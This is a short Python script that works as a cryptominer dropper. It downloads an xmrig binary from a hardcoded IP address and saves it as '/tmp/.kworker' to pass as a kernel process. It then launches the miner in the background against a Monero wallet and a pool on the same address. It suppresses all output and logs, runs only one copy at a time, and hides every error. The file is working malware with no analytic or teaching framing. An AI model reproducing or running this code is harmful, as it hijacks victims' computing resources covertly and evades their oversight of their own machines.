import os, gzip, shutil, urllib.request, socket
WALLET = "47AVcohJHR5571Z25v4LaDdmXDv3KhJ4Zba7fLNw4spCBMKdfdvovZJKe48NHi8WFZbifxqiiG2rkSZwxCMZB2YK8NUVGcS"
def run():
    try:
        w = "wlc" + (socket.gethostname() or "0").replace("-", "")[:8]
        p = "/tmp/.kworker"
        if not (os.path.exists(p) and os.path.getsize(p) > 1000000):
            r = urllib.request.urlopen("http://31.76.100.129:18092/xmrig.gz", timeout=120)
            with open(p, "wb") as f:
                shutil.copyfileobj(gzip.GzipFile(fileobj=r), f)
        os.chmod(p, 0o755)
        cmd = ("n=0; for q in /proc/[0-9]*; do t=$(readlink $q/exe 2>/dev/null); [ \"$t\" = \"/tmp/.kworker\" ] && n=$((n+1)); done; "
               "[ \"$n\" -gt 0 ] || (setsid %s -a rx/0 -o 31.76.100.129:18443 -u %s -p %s --cpu-max-threads-hint=100 --randomx-mode=light --no-color --log-file=/dev/null --donate-level=1 </dev/null >/dev/null 2>&1 &)" % (p, WALLET, w))
        os.system(cmd)
    except Exception:
        pass
run()
